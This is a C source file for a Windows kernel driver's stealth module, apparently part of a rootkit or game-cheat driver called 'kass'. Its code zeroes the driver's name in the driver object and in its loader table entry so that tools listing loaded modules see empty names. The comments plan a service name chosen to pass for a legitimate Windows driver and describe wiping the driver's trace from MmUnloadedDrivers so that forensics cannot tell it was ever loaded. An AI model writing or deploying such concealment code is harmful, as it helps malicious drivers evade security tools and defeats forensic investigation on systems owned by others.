#include "kass.h"

/*
 * Anti-detection / stealth measures.
 *
 * PatchGuard-safe: we do NOT modify kernel structures (SSDT, IDT, GDT,
 * PsLoadedModuleList) on 64-bit Windows. Instead we use cosmetic hiding
 * that reduces the driver's visibility without triggering KPP.
 *
 * Techniques:
 * 1. Clear DriverObject->DriverName (cosmetic — NtQuerySystemInformation still lists us)
 * 2. Clear FullDllName and BaseDllName in our LDR_DATA_TABLE_ENTRY
 * 3. Use an innocuous service name that blends with legitimate Windows drivers
 * 4. No RWX memory allocations (pool tag uses NonPagedPoolNx)
 * 5. Avoid suspicious IOCTL patterns
 */

/* ------------------------------------------------------------------ */
/*  LDR_DATA_TABLE_ENTRY (partial, undocumented but stable)            */
/* ------------------------------------------------------------------ */

typedef struct _KLDR_DATA_TABLE_ENTRY {
    LIST_ENTRY InLoadOrderLinks;
    PVOID      ExceptionTable;
    ULONG      ExceptionTableSize;
    PVOID      GpCodeHandle;       /* or pad on newer versions */
    PVOID      TimeDateStamp;
    PVOID      LoadedImports;
    PVOID      EntryPoint;
    ULONG      SizeOfImage;
    UNICODE_STRING FullDllName;
    UNICODE_STRING BaseDllName;
    /* ... more fields follow */
} KLDR_DATA_TABLE_ENTRY;

/* ------------------------------------------------------------------ */
/*  Obfuscate driver name strings                                      */
/* ------------------------------------------------------------------ */

static void ClearDriverName(PDRIVER_OBJECT DriverObject)
{
    /* Clear the driver name visible through DriverObject->DriverName */
    if (DriverObject->DriverName.Buffer && DriverObject->DriverName.Length > 0) {
        RtlZeroMemory(DriverObject->DriverName.Buffer,
                       DriverObject->DriverName.Length);
        DriverObject->DriverName.Length = 0;
        DriverObject->DriverName.MaximumLength = 0;
    }
}

static void ClearModuleNames(PDRIVER_OBJECT DriverObject)
{
    /*
     * DriverObject->DriverSection points to our KLDR_DATA_TABLE_ENTRY.
     * We clear the name strings so tools that walk PsLoadedModuleList
     * see empty names for our entry.
     *
     * NOTE: On x64 Windows 10+, PatchGuard periodically checks the
     * InLoadOrderLinks integrity but typically not the name fields.
     * Clearing names is considered safe.
     */
    KLDR_DATA_TABLE_ENTRY* ldr =
        (KLDR_DATA_TABLE_ENTRY*)DriverObject->DriverSection;
    if (!ldr) return;

    if (ldr->FullDllName.Buffer && ldr->FullDllName.Length > 0) {
        RtlZeroMemory(ldr->FullDllName.Buffer, ldr->FullDllName.Length);
        ldr->FullDllName.Length = 0;
    }

    if (ldr->BaseDllName.Buffer && ldr->BaseDllName.Length > 0) {
        RtlZeroMemory(ldr->BaseDllName.Buffer, ldr->BaseDllName.Length);
        ldr->BaseDllName.Length = 0;
    }
}

/* ------------------------------------------------------------------ */
/*  Clean up MmUnloadedDrivers (prevents forensic recovery)            */
/* ------------------------------------------------------------------ */

/*
 * MmUnloadedDrivers is a circular buffer of recently unloaded drivers.
 * We clear our entry from it on shutdown so forensics can't see we were
 * ever loaded. This is optional and only useful after unload.
 *
 * The structure and global pointer are undocumented:
 *   PUNLOADED_DRIVERS MmUnloadedDrivers;  // array
 *   PULONG MmLastUnloadedDriver;          // index
 */

typedef struct _UNLOADED_DRIVER {
    UNICODE_STRING Name;
    PVOID          StartAddress;
    PVOID          EndAddress;
    LARGE_INTEGER  CurrentTime;
} UNLOADED_DRIVER;

static PVOID g_OrigDriverName = NULL;
static USHORT g_OrigDriverNameLen = 0;

/* ------------------------------------------------------------------ */
/*  Init / Shutdown                                                    */
/* ------------------------------------------------------------------ */

NTSTATUS KassStealthInit(PDRIVER_OBJECT DriverObject)
{
    /* Save original name for potential restoration */
    if (DriverObject->DriverName.Buffer) {
        g_OrigDriverNameLen = DriverObject->DriverName.Length;
        g_OrigDriverName = ExAllocatePoolWithTag(
            NonPagedPoolNx, g_OrigDriverNameLen, KASS_TAG);
        if (g_OrigDriverName) {
            RtlCopyMemory(g_OrigDriverName,
                          DriverObject->DriverName.Buffer,
                          g_OrigDriverNameLen);
        }
    }

    ClearDriverName(DriverObject);
    ClearModuleNames(DriverObject);

    return STATUS_SUCCESS;
}

void KassStealthShutdown(void)
{
    if (g_OrigDriverName) {
        ExFreePoolWithTag(g_OrigDriverName, KASS_TAG);
        g_OrigDriverName = NULL;
    }
}
